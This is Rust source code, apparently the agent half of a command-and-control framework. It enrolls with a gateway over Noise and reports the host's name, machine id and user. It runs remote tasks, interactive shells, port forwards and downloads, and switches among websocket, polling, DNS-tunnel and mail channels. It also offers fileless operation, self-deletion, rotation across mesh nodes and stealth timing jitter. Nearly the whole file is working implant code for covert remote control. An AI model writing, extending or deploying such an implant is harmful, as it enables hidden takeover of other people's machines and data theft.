    crate::logging::init(args.debug || std::env::var("C2_DEBUG").ok().as_deref() == Some("1"));
    if args.self_delete {
        selfdestruct::arm();
    }
    let token = args
        .token
        .clone()
        .or_else(|| std::env::var("C2_TOKEN").ok())
        .filter(|value| !value.is_empty());
    if token.is_none() && args.gateway.is_none() {
        eprintln!(
            "usage: c2 agent --gateway <host:port> --enroll <token> --server-pubkey <hex> [--id name] [--tags a,b]"
        );
        std::process::exit(1);
    }
    let token = token.unwrap_or_default();

    let fileless = std::env::var("C2_FILELESS").ok().as_deref() == Some("1");
    let memory_keys: Mutex<Option<c2_noise::StaticKeys>> = Mutex::new(None);
    let saved = if fileless {
        session::AgentState::default()
    } else {
        session::load(&args.state)
    };
    let mut agent_id = args
        .id
        .clone()
        .or_else(|| saved.id.clone())
        .unwrap_or_else(|| "agent".to_string());
    let host = machine::hostname();
    let machineid = machine::machine_id();
    let user = std::env::var("USERNAME")
        .or_else(|_| std::env::var("USER"))
        .unwrap_or_else(|_| "user".to_string());
    let mut hello = json!({
        "type": msg::HELLO,
        "token": token,
        "host": host,
        "machineid": machineid,
        "user": user,
        "os": std::env::consts::OS,
        "tags": args.tags.clone(),
    });
    if args.id.is_some() || saved.id.is_some() {
        hello["id"] = json!(agent_id);
    }
    if let Some(saved_session) = &saved.session {
        if agent_id != "agent" {
            hello["session"] = json!(saved_session);
        }
    }
    if let Some(saved_token) = &saved.token {
        hello["token"] = json!(saved_token);
    }
    if let Some(mailbox) = &args.mail_address {
        hello["mailbox"] = json!(mailbox);
    }

    // The agent's static Noise keypair. Only needed when talking to a
    // gateway; without one the transport is configured by hand.
    let noise_identity = if args.gateway.is_some() {
        let pinned = match pinned_server_key(&args) {
            Ok(pinned) => pinned,
            Err(error) => {
                eprintln!("{error}");
                std::process::exit(1);
            }
        };
        let keys = if fileless {
            // Nothing may touch the disk: the identity lives for this run.
            // Drop the lock before generating, or the store below deadlocks.
            let cached = { memory_keys.lock().expect("keys").as_ref().cloned() };
            match cached {
                Some(keys) => keys,
                None => match c2_noise::StaticKeys::generate() {
                    Ok(keys) => {
                        *memory_keys.lock().expect("keys") = Some(keys.clone());
                        keys
                    }
                    Err(error) => {
                        eprintln!("agent key: {error}");
                        std::process::exit(1);
                    }
                },
            }
        } else {
            match c2_noise::FileKeyStore::new(&args.key).load_or_create() {
                Ok(keys) => keys,
                Err(error) => {
                    eprintln!("agent key: {error}");
                    std::process::exit(1);
                }
            }
        };
        tracing::debug!(public = %keys.public_hex(), "static identity loaded");
        Some(NoiseIdentity {
            keys,
            pinned,
            campaign: args.campaign.clone(),
        })
    } else {
        None
    };

    let mut beacons: Vec<beacon::Settings> = Vec::new();
    let mut node_plans: Vec<NodePlan> = Vec::new();
    let mesh_credential: Mutex<Option<Value>> = Mutex::new(None);
    let mut current_node = String::new();
    let mut resolved = match args.gateway.clone() {
        Some(gateway) => {
            let identity = noise_identity.as_ref().expect("checked above");
            let reply = provision_loop(&gateway, &hello, args.enroll.as_deref(), identity).await;
            if let Some(id) = reply
                .get("agent")
                .or_else(|| reply.get("id"))
                .and_then(Value::as_str)
                .filter(|value| !value.is_empty())
            {
                agent_id = id.to_string();
                hello["id"] = json!(agent_id);
            }
            if let Some(token) = reply.get("session").and_then(Value::as_str) {
                hello["session"] = json!(token);
            }
            if let Some(token) = reply.get("token").and_then(Value::as_str) {
                // Per-agent data-channel bearer; the only fleet-wide secret
                // is the server public key.
                hello["token"] = json!(token);
                tracing::debug!(agent = %agent_id, "agent token issued");
            }
            if !fileless {
                session::save(
                    &args.state,
                    &session::AgentState {
                        id: Some(agent_id.clone()),
                        session: hello
                            .get("session")
                            .and_then(Value::as_str)
                            .map(str::to_string),
                        token: hello
                            .get("token")
                            .and_then(Value::as_str)
                            .map(str::to_string),
                    },
                );
            }
            let config = reply
                .get("config")
                .cloned()
                .unwrap_or_else(|| reply.clone());
            // Other mesh nodes: adopt each one with the shared credential so
            // any node can serve this agent, and collect their beacon targets.
            if let Some(settings) = beacon_settings(&config) {
                beacons.push(settings);
            }
            current_node = config
                .get("node")
                .and_then(Value::as_str)
                .unwrap_or_default()
                .to_string();
            let primary_pin = noise_identity
                .as_ref()
                .map(|identity| identity.pinned)
                .unwrap_or([0u8; c2_noise::KEY_LEN]);
            if let (Some(url), Some(token)) = (
                config.get("httpUrl").and_then(Value::as_str),
                hello.get("token").and_then(Value::as_str),
            ) {
                node_plans.push(NodePlan {
                    node: current_node.clone(),
                    gateway: args.gateway.clone().unwrap_or_default(),
                    pin: primary_pin,
                    http_url: url.to_string(),
                    token: token.to_string(),
                    session: hello
                        .get("session")
                        .and_then(Value::as_str)
                        .map(str::to_string),
                    config: config.clone(),
                });
            }
            let credential = config.get("meshCredential").cloned();
            if let Some(credential) = &credential {
                if let Ok(mut slot) = mesh_credential.lock() {
                    *slot = Some(credential.clone());
                }
            }
            let nodes = config
                .get("meshNodes")
                .and_then(Value::as_array)
                .cloned()
                .unwrap_or_default();
            for node in &nodes {
                let Some(gateway) = node.get("gateway").and_then(Value::as_str) else {
                    continue;
                };
                // The node that just answered was provisioned above; adopting
                // it again would only churn its bearer.
                if node.get("node").and_then(Value::as_str) == Some(current_node.as_str()) {
                    continue;
                }
                let Some(pin) = node
                    .get("pubkey")
                    .and_then(Value::as_str)
                    .and_then(|value| c2_noise::unhex(value).ok())
                else {
                    continue;
                };
                let Some(credential) = credential.as_ref() else {
                    continue;
                };
                match try_provision(
                    gateway,
                    &hello,
                    None,
                    Some(credential),
                    &identity.keys,
                    &pin,
                    &identity.campaign,
                )
                .await
                {
                    Ok(other) => {
                        if let Some(config) = other.get("config") {
                            if let Some(settings) = beacon_settings(config) {
                                beacons.push(settings);
                            }
                            if let Some(url) = config.get("httpUrl").and_then(Value::as_str) {
                                let token = other
                                    .get("token")
                                    .and_then(Value::as_str)
                                    .map(str::to_string)
                                    .unwrap_or_default();
                                node_plans.push(NodePlan {
                                    node: node
                                        .get("node")
                                        .and_then(Value::as_str)
                                        .unwrap_or_default()
                                        .to_string(),
                                    gateway: gateway.to_string(),
                                    pin,
                                    http_url: url.to_string(),
                                    token,
                                    session: other
                                        .get("session")
                                        .and_then(Value::as_str)
                                        .map(str::to_string),
                                    config: config.clone(),
                                });
                            }
                        }
                        tracing::debug!(node = %gateway, "mesh node provisioned");
                    }
                    Err(error) => {
                        tracing::debug!(node = %gateway, error = %error, "mesh node unreachable");
                    }
                }
            }
            match resolved_from_config(&config, &mut hello) {
                Ok(resolved) => resolved,
                Err(error) => {
                    tracing::error!(error = %error, "provision config rejected");
                    std::process::exit(1);
                }
            }
        }
        None => match resolved_from_args(&args) {
            Ok(resolved) => resolved,
            Err(error) => {
                eprintln!("{error}");
                std::process::exit(1);
            }
        },
    };
    // A `baseline` reconfigure restores exactly this config, even when the
    // server holds no provisioning record for a direct-mode agent.
    let initial_resolved = resolved.clone();

    let (events, mut events_rx) = mpsc::unbounded_channel::<Event>();
    let out: Arc<Mutex<Option<mpsc::UnboundedSender<Value>>>> = Arc::new(Mutex::new(None));
    let send: SendFn = {
        let out = out.clone();
        Arc::new(move |payload: String| {
            let out = out.clone();
            Box::pin(async move {
                let value: Value = serde_json::from_str(&payload).unwrap_or(Value::Null);
                let sender = out.lock().expect("out mutex").clone();
                match sender {
                    Some(tx) => tx.send(value).map_err(|_| "closed".to_string()),
                    None => Err("no-transport".to_string()),
                }
            })
        })
    };
    let outbox = Outbox::spawn(send, Duration::from_secs(2));

    let transport_dns = resolved.transport.eq_ignore_ascii_case("dns");
    let transport_mail = resolved.transport.to_ascii_lowercase().starts_with("mail");
    let _ = (transport_dns, transport_mail);
    let rt = Arc::new(Runtime {
        token: hello
            .get("token")
            .and_then(Value::as_str)
            .unwrap_or_default()
            .to_string(),
        agent_id,
        hello: Mutex::new(hello),
        events,
        out,
        connected: Arc::new(AtomicBool::new(false)),
        ws_pending: Arc::new(AtomicBool::new(false)),
        poll_cancel: Arc::new(AtomicBool::new(false)),
        epoch: Arc::new(AtomicU64::new(0)),
        batch: tokio::sync::Mutex::new(BatchShell::new()),
        pty: tokio::sync::Mutex::new(None),
        outbox,
        download_cap: Arc::new(AtomicUsize::new(download_cap(&resolved.transport))),
        seen_messages: Mutex::new(HashSet::new()),
        state_path: args.state.clone(),
        key_path: args.key.clone(),
        beacons: Mutex::new(beacons.clone()),
        node_plans: Mutex::new(node_plans.clone()),
        current_node: Mutex::new(current_node.clone()),
        mesh_credential: Mutex::new(mesh_credential.lock().expect("credential").clone()),
        forwards: tokio::sync::Mutex::new(HashMap::new()),
    });

    tracing::debug!(
        plans = node_plans.len(),
        beacons = beacons.len(),
        node = %current_node,
        "mesh plans ready"
    );
    let mut epoch = 0u64;
    let mut handles: Vec<JoinHandle<()>> = Vec::new();
    start_transport(&rt, &resolved, epoch, &mut handles);
    // Beacon and rotation are not transports: a channel swap must not abort
    // them (the reconfigure path drains `handles`).
    if !beacons.is_empty() {
        tokio::spawn(beacon::run(rt.clone()));
    }
    let identity_arc = noise_identity
        .as_ref()
        .map(|identity| std::sync::Arc::new(identity.clone()));
    if node_plans.len() > 1 {
        if let Some(identity) = identity_arc.clone() {
            tokio::spawn(rotation::run(rt.clone(), identity));
        }
    }

    // Keep the short-lived session alive while this process runs. If the
    // session was revoked or expired, fall back to the enrollment token when
    // one was supplied at startup.
    if args.gateway.is_some() {
        let rt = rt.clone();
        let enroll = args.enroll.clone();
        let identity = identity_arc.clone();
        tokio::spawn(async move {
            let Some(identity) = identity else { return };
            loop {
                tokio::time::sleep(Duration::from_secs(300)).await;
                let hello = hello_value(&rt);
                if hello.get("session").is_none() {
                    continue;
                }
                // Refresh whichever node currently carries the channel; in
                // stealth mode that is not always the first one.
                let current = rt
                    .current_node
                    .lock()
                    .map(|node| node.clone())
                    .unwrap_or_default();
                let plan = rt
                    .node_plans
                    .lock()
                    .ok()
                    .and_then(|plans| plans.iter().find(|plan| plan.node == current).cloned());
                let Some(plan) = plan else { continue };
                let credential = rt
                    .mesh_credential
                    .lock()
                    .ok()
                    .and_then(|value| value.clone());
                match try_provision(
                    &plan.gateway,
                    &hello,
                    None,
                    credential.as_ref(),
                    &identity.keys,
                    &plan.pin,
                    &identity.campaign,
                )
                .await
                {
                    Ok(reply) => {
                        let mut updated = hello_value(&rt);
                        if let Some(token) = reply.get("session") {
                            updated["session"] = token.clone();
                        }
                        if let Some(token) = reply.get("token") {
                            updated["token"] = token.clone();
                        }
                        set_hello(&rt, updated);
                        if let Ok(mut plans) = rt.node_plans.lock() {
                            if let Some(entry) =
                                plans.iter_mut().find(|entry| entry.node == plan.node)
                            {
                                if let Some(token) = reply.get("token").and_then(Value::as_str) {
                                    entry.token = token.to_string();
                                }
                                if let Some(session) = reply.get("session").and_then(Value::as_str)
                                {
                                    entry.session = Some(session.to_string());
                                }
                            }
                        }
                    }
                    Err(error) => {
                        tracing::debug!(error = %error, "session refresh failed");
                        let Some(enroll) = enroll.as_deref() else {
                            continue;
                        };
                        let mut retry = hello_value(&rt);
                        if let Some(object) = retry.as_object_mut() {
                            object.remove("session");
                        }
                        let _ = try_provision(
                            &plan.gateway,
                            &retry,
                            Some(enroll),
                            None,
                            &identity.keys,
                            &plan.pin,
                            &identity.campaign,
                        )
                        .await;
                    }
                }
            }
        });
    }

    let mut failures: u32 = 0;
    let mut poll_handle: Option<JoinHandle<()>> = None;
    let mut stdin_open = true;
    let mut lines = tokio::io::BufReader::new(tokio::io::stdin()).lines();

    loop {
        tokio::select! {
            _ = tokio::signal::ctrl_c() => {
                pty_close(&rt).await;
                std::process::exit(0);
            }
            line = lines.next_line(), if stdin_open => {
                match line {
                    Ok(Some(text)) => {
                        if matches!(text.trim(), "exit" | "quit") {
                            pty_close(&rt).await;
                            std::process::exit(0);
                        }
                    }
                    _ => stdin_open = false,
                }
            }
            maybe_event = events_rx.recv() => {
                let Some(event) = maybe_event else { break };
                match event {
                    Event::Up => {
                        failures = 0;
                        rt.poll_cancel.store(true, Ordering::SeqCst);
                        if let Some(handle) = poll_handle.take() {
                            handle.abort();
                        }
                    }
                    Event::Down => {
                        if rt.epoch.load(Ordering::SeqCst) != epoch {
                            continue;
                        }
                        failures += 1;
                        if failures >= 3 && poll_handle.is_none() {
                            poll_handle = Some(start_poll(rt.clone(), resolved.http_url.clone()));
                        }
                        let delay = if poll_handle.is_some() {
                            Duration::from_secs(30)
                        } else {
                            Duration::from_secs(5)
                        };
                        let retry = rt.clone();
                        let retry_url = resolved.ws_url.clone();
                        let retry_epoch = epoch;
                        tokio::spawn(async move {
                            tokio::time::sleep(delay).await;
                            if retry.epoch.load(Ordering::SeqCst) == retry_epoch
                                && !retry.connected.load(Ordering::SeqCst)
                            {
                                spawn_ws(retry.clone(), retry_url, retry_epoch);
                            }
                        });
                    }
                    Event::Task { id, cmd } => {
                        tokio::spawn(handle_task(rt.clone(), id, cmd));
                    }
                    Event::PtyIn(bytes) => pty_write(&rt, &bytes).await,
                    Event::Resize { cols, rows } => pty_resize(&rt, cols, rows).await,
                    Event::PtyClose => pty_close(&rt).await,
                    Event::PtyOpen => pty_resize(&rt, 120, 30).await,
                    Event::FwdOpen { id, host, port } => {
                        // Register synchronously on the event loop so a
                        // fwd-data for this id cannot overtake the stream.
                        port_forward::open(&rt, id, host, port).await;
                    }
                    Event::FwdData { id, data } => {
                        port_forward::write(&rt, id, data).await;
                    }
                    Event::FwdAck { id, n } => port_forward::ack(&rt, id, n).await,
                    Event::FwdClose { id } => port_forward::close(&rt, id).await,
                    Event::Control(value) => {
                        tokio::spawn(download::handle(rt.clone(), value));
                    }
                    Event::Message(value) => {
                        tokio::spawn(handle_message(rt.clone(), value));
                    }
                    Event::Reconfigure(value) => {
                        let config = value.get("config").cloned().unwrap_or(value.clone());
                        let mut updated_hello = hello_value(&rt);
                        match next_resolved(&initial_resolved, &config) {
                            Ok(next) => {
                                if let Some((_, address, _)) = &next.mail {
                                    updated_hello["mailbox"] = json!(address);
                                }
                                for handle in handles.drain(..) {
                                    handle.abort();
                                }
                                if let Some(handle) = poll_handle.take() {
                                    handle.abort();
                                }
                                *rt.out.lock().expect("out mutex") = None;
                                rt.connected.store(false, Ordering::SeqCst);
                                rt.ws_pending.store(false, Ordering::SeqCst);
                                rt.poll_cancel.store(true, Ordering::SeqCst);
                                failures = 0;
                                epoch = rt.epoch.fetch_add(1, Ordering::SeqCst) + 1;
                                set_hello(&rt, updated_hello);
                                rt.download_cap
                                    .store(download_cap(&next.transport), Ordering::SeqCst);
                                if !transport_supports_pty(&next.transport) {
                                    // dns/mail cannot carry PTY frames: drop the
                                    // shell instead of leaving it talking to a
                                    // channel that discards its output.
                                    if let Some(mut shell) = rt.pty.lock().await.take() {
                                        shell.kill();
                                        tracing::info!(
                                            transport = %next.transport,
                                            "PTY session closed (transport cannot carry it)"
                                        );
                                    }
                                }
                                if !transport_supports_forward(&next.transport) {
                                    // A forward only lives on ws; leaving it
                                    // behind would leave a dead listener.
                                    port_forward::close_all(&rt).await;
                                    tracing::info!(
                                        transport = %next.transport,
                                        "forward streams closed (transport cannot carry them)"
                                    );
                                }
                                tracing::info!(transport = %next.transport, "transport switched");
                                resolved = next;
                                start_transport(&rt, &resolved, epoch, &mut handles);
                            }
                            Err(error) => {
                                tracing::error!(error = %error, "reconfigure rejected");
                            }
                        }
                    }
                }
            }
        }
    }
}

fn transport_supports_pty(transport: &str) -> bool {
    transport.eq_ignore_ascii_case("ws")
}

/// Forward streams ride the websocket only; a reconfigure to poll/dns/mail
/// closes them (the server drops the matching listeners).
fn transport_supports_forward(transport: &str) -> bool {
    transport.eq_ignore_ascii_case("ws")
}

fn download_cap(transport: &str) -> usize {
    if transport.eq_ignore_ascii_case("dns") {
        // Query names carry 35 bytes per packet and the server reassembles at
        // most MAX_FRAME_CHUNKS of them.
        1000
    } else if transport.to_ascii_lowercase().starts_with("mail") {
        16 * 1024
    } else {
        usize::MAX
    }
}

fn start_transport(
    rt: &Arc<Runtime>,
    resolved: &Resolved,
    epoch: u64,
    handles: &mut Vec<JoinHandle<()>>,
) {
    if resolved.transport.eq_ignore_ascii_case("dns") {
        let server = resolved.dns_server.clone().expect("resolved");
        // The DNS loop only moves frames; task execution stays on the event
        // loop, exactly like the WS and poll transports.
        handles.push(tokio::spawn(dns_client::run(
            rt.clone(),
            server,
            std::sync::Arc::new(dns_client::Options {
                label: resolved.dns_label.clone(),
                key: resolved.dns_key,
                suffix: resolved.dns_suffix.clone(),
            }),
        )));
    } else if resolved.transport.to_ascii_lowercase().starts_with("mail") {
        let (config, address, server_address) = resolved.mail.clone().expect("resolved");
        handles.push(tokio::spawn(mail_client::run(
            rt.clone(),
            config,
            address,
            server_address,
        )));
    } else if resolved.force_poll {
        handles.push(start_poll(rt.clone(), resolved.http_url.clone()));
    } else {
        handles.push(spawn_ws(rt.clone(), resolved.ws_url.clone(), epoch));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn poll_needs_only_an_http_endpoint() {
        let mut hello = json!({});
        let config = json!({
            "transport": "poll",
            "httpUrl": "http://127.0.0.1:8080",
        });
        let resolved = resolved_from_config(&config, &mut hello).expect("poll config");
        assert_eq!(resolved.transport, "poll");
        assert!(resolved.force_poll);
    }

    #[test]
    fn baseline_reconfigure_returns_the_startup_resolved() {
        let mut hello = json!({});
        let initial = resolved_from_config(
            &json!({
                "transport": "poll",
                "httpUrl": "http://127.0.0.1:8080",
            }),
            &mut hello,
        )
        .expect("startup config");
        let restored =
            next_resolved(&initial, &json!({ "transport": "baseline" })).expect("baseline");
        assert_eq!(restored.transport, initial.transport);
        assert_eq!(restored.ws_url, initial.ws_url);
        assert_eq!(restored.http_url, initial.http_url);
        assert_eq!(restored.force_poll, initial.force_poll);
        assert_eq!(restored.dns_server, initial.dns_server);
        assert_eq!(restored.dns_label, initial.dns_label);
        assert_eq!(restored.dns_key, initial.dns_key);
        assert_eq!(restored.dns_suffix, initial.dns_suffix);
        assert!(restored.mail.is_none());
    }
}

#[cfg(test)]
mod poll_tests {
    use super::*;

    #[test]
    fn poll_delay_clamps_and_defaults() {
        assert_eq!(poll_delay(None, false, 200, 3_600_000), Duration::ZERO);
        assert_eq!(
            poll_delay(Some(0), false, 200, 3_600_000),
            Duration::from_millis(200)
        );
        assert_eq!(
            poll_delay(Some(u64::MAX), false, 200, 3_600_000),
            Duration::from_millis(3_600_000)
        );
        assert_eq!(
            poll_delay(Some(5_000), false, 200, 3_600_000),
            Duration::from_millis(5_000)
        );
    }

    #[test]
    fn stealth_delay_expands_between_one_and_four_times() {
        for _ in 0..200 {
            let delay = poll_delay(Some(5_000), true, 200, 3_600_000).as_millis() as u64;
            assert!((5_000..20_000).contains(&delay), "delay={delay}");
        }
    }
}
